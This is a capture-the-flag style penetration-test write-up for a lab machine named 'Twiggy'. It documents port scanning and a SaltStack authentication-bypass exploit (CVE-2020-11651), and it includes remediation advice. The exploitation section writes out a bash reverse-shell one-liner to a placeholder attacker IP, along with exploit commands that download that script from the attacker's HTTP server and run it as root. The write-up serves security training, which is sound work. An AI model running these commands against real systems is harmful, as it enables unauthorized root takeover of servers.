# Twiggy

## 1. Machine Information
- **Target IP:** `192.168.x.62`
- **OS:** Linux
- **Difficulty:** Intermediate
- **Attack Summary:** Exploiting **SaltStack** authentication bypass/remote code execution (`CVE-2020-11651`, `EDB-ID: 48421`) on ZeroMQ port `4506` allowed downloading and executing `reverseshell.sh` from a Python HTTP server to gain a `root` shell on `twiggy`.
---

## 2. Initial Access

- **Vulnerability Explanation:** SaltStack exposes ZeroMQ communication ports (`4505` and `4506`) vulnerable to authentication bypass and remote code execution (`CVE-2020-11651`, `EDB-ID: 48421`), allowing arbitrary command execution on the Salt master (`twiggy`) as `root`.[cite: 5, 6, 7, 8, 9, 11]
- **Vulnerability Fix:** Upgrade SaltStack to a patched version (`>= 3000.2`, `>= 2019.2.4`, or patched `2017.*`/`2018.*` builds), restrict access to Salt master ports (`4505`/`4506`) with firewall rules, and isolate management interfaces from untrusted networks.[cite: 7, 8]
- **Severity:** Critical
- **Steps to reproduce the attack:** Ran a full TCP port scan with `nmap`, identifying ZeroMQ services on ports `4505` and `4506` associated with SaltStack. Located `Saltstack 3000.1 - Remote Code Execution` (`EDB-ID: 48421`, `CVE-2020-11651`) via `searchsploit`, hosted `reverseshell.sh` over HTTP, started a Netcat listener on port `8000`, and used the exploit script to download, make executable, and run `reverseshell.sh` on the target to obtain a `root` shell.

## 3. Service Enumeration

| IP Address | Ports Open |
| :--- | :--- |
| `192.168.x.62` | TCP: 22, 53, 80, 4505, 4506, 8000 |

```bash
nmap -sV -sC -A -T4 --open -p- 192.168.x.62 -oN nmap-192.168.x.62.txt
```
```bash
# Nmap 7.99 scan initiated Tue Oct 20 02:18:54 2026 as: /usr/lib/nmap/nmap --privileged -sV -sC -A -T4 --open -p- -oN nmap-192.168.x.62.txt 192.168.206.62
Nmap scan report for 192.168.206.62
Host is up (0.043s latency).
Not shown: 65529 filtered tcp ports (no-response)
Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.4 (protocol 2.0)
| ssh-hostkey: 
|   2048 44:7d:1a:56:9b:68:ae:f5:3b:f6:38:17:73:16:5d:75 (RSA)
|   256 1c:78:9d:83:81:52:f4:b0:1d:8e:32:03:cb:a6:18:93 (ECDSA)
|_  256 08:c9:12:d9:7b:98:98:c8:b3:99:7a:19:82:2e:a3:ea (ED25519)
53/tcp   open  domain  NLnet Labs NSD
80/tcp   open  http    nginx 1.16.1
|_http-server-header: nginx/1.16.1
4505/tcp open  zmtp    ZeroMQ ZMTP 2.0
4506/tcp open  zmtp    ZeroMQ ZMTP 2.0
8000/tcp open  http    nginx 1.16.1
|_http-title: Site doesn't have a title (application/json).
|_http-open-proxy: Proxy might be redirecting requests
|_http-server-header: nginx/1.16.1
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running (JUST GUESSING): Linux 3.X|4.X|2.6.X|5.X (97%), MikroTik RouterOS 7.X (91%)
OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:2.6 cpe:/o:linux:linux_kernel:5 cpe:/o:linux:linux_kernel:6 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
Aggressive OS guesses: Linux 3.10 - 4.11 (97%), Linux 3.2 - 4.14 (97%), Linux 3.13 - 4.4 (91%), Linux 3.8 - 3.16 (91%), Linux 2.6.32 - 3.13 (91%), Linux 3.4 - 3.10 (91%), Linux 4.15 (91%), Linux 4.15 - 5.19 (91%), Linux 5.0 - 5.14 (91%), Linux 5.14 - 6.8 (91%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 4 hops

TRACEROUTE (using port 22/tcp)
HOP RTT      ADDRESS
1   43.35 ms 192.168.45.1
2   43.28 ms 192.168.45.254
3   43.47 ms 192.168.251.1
4   43.82 ms 192.168.206.62

OS and Service detection performed. Please report any incorrect results at [https://nmap.org/submit/](https://nmap.org/submit/) .
# Nmap done at Tue Oct 20 02:21:56 2026 -- 1 IP address (1 host up) scanned in 182.34 seconds
```

## 4. Initial Access - SaltStack RCE
ZeroMQ ports `4505` and `4506` indicate a **SaltStack** deployment. Searching with `searchsploit` reveals an RCE exploit for SaltStack (`EDB-ID: 48421`, `CVE-2020-11651` / `CVE-2020-11652`):

```bash
searchsploit SaltStack
```
![Searchsploit SaltStack results](./assets/1-searchsploit.png)

Host `reverseshell.sh` via a Python HTTP server, open a listener on the attacking machine, and execute commands on the target to download, chmod, and run the payload:
```bash
echo 'bash -i >& /dev/tcp/<Attacker-IP>/<Port> 0>&1' > reverseshell.sh
```
```bash
python3 -m http.server 80
```
```bash
rlwrap nc -lvnp 8000
```
```bash
python3 exploit.py --master 192.168.x.62 --exec "curl -o /root/reverseshell.sh http://<Attacker-IP>/reverseshell.sh"
python3 exploit.py --master 192.168.x.62 --exec "chmod +x /root/reverseshell.sh"
python3 exploit.py --master 192.168.x.62 --exec "bash /root/reverseshell.sh"
```
![Exploit execution](./assets/2-saltstack-exploit.png)

Successfully established a connection to the target machine:
![Connection established to target](./assets/3-target-connection.png)

---

## 5. Post-Exploitation

Proof.txt value:
```bash
cat /root/proof.txt && whoami && hostname && ip addr show
```

![proof](./assets/4-proof.png)